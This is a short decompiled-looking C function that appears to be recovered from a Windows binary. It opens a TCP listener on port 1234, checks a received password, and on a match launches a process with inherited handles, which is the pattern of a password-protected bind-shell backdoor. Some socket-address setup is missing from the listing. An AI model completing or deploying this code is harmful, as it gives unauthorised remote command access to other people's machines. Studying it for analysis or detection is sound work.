extern char g_4a2164;
extern char g_4a2168;
extern char g_4a217c;
extern char g_4a218c;

void VM_1()
{
    unsigned int *v0;  // [bp-0x2fc]
    char v1;  // [bp-0x2cc]
    char v2;  // [bp-0x284]
    char v3;  // [bp-0x274]
    char v4;  // [bp-0x264]
    char v5;  // [bp-0xd4]
    unsigned int *v7;  // eax
    unsigned int *v8;  // eax
    unsigned int *v9;  // esi
    unsigned int v10;  // eax

    WSAStartup(514, &v4);
    v7 = WSASocketA(2, 1, 6, NULL, 0, 0);
    htons(1234);
    htonl(0);
    bind(v7, &v3, 16);
    listen(v7, 1);
    v8 = accept(v7, &v3, NULL);
    v9 = v8;
    memset(&v5, NULL, 0xc8);
    recv(v9, &v5, 200, 0);
    v10 = strcmp(&v5, &g_4a2164);
    v0 = v9;
    if (!v10)
    {
        send(v0, &g_4a217c, 13, 0);
        CreateProcessA(NULL, &g_4a218c, NULL, NULL, 1, 0, NULL, NULL, &v1, &v2);
    }
    else
    {
        send(v0, &g_4a2168, 16, 0);
        closesocket(v0);
    }
    security_check_cookie(3141592654);
    return;
}
